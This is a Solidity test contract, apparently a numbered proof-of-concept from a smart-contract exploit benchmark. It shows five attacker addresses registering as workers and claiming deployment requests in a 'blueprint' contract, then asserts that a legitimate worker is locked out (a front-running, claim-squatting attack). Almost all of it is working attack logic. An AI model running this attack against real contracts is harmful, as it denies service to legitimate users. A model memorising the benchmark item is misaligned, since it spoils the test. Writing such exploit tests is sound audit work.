// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L02_r1 is ExhibitHarness {
    uint256 private constant SWARM = 5;

    bytes32[] private _projects;
    bytes32[] private _requests;
    address[] private _attackers;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createRequests() private {
        address user = address(0x1234);
        mockToken.mint(user, 1000e18);

        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        for (uint256 i = 0; i < SWARM + 1; i++) {
            bytes32 pid = bytes32(uint256(0x1000 + i));

            vm.prank(user);
            bytes32 rid = blueprint.createAgentWithToken(
                pid,
                "proposal",
                address(0),
                "https://server",
                address(mockToken)
            );

            _projects.push(pid);
            _requests.push(rid);
        }
    }

    function _registerAndClaimSwarm() private {
        for (uint256 i = 0; i < SWARM; i++) {
            address attacker = vm.addr(0xB0B + i);
            _attackers.push(attacker);

            vm.prank(attacker);
            blueprint.setWorkerPublicKey(bytes("key"));
        }

        for (uint256 i = 0; i < SWARM; i++) {
            vm.prank(_attackers[i]);
            blueprint.submitDeploymentRequest(_projects[i + 1], _requests[i + 1]);
        }
    }

    function _deployWorker(bytes32 requestID) private view returns (address) {
        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        return worker;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();
        _createRequests();

        address legitWorker = address(0xCAFE);

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature(
                "submitDeploymentRequest(bytes32,bytes32)",
                _projects[0],
                _requests[0]
            )
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        _registerAndClaimSwarm();

        for (uint256 i = 0; i < SWARM; i++) {
            assertEq(
                _deployWorker(_requests[i + 1]),
                _attackers[i],
                "swarm did not claim request"
            );
        }

        vm.prank(legitWorker);
        bool okAfter = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature(
                "submitDeploymentRequest(bytes32,bytes32)",
                _projects[1],
                _requests[1]
            )
        );
        assertFalse(okAfter, "legit worker claimed after swarm attack");
    }
}
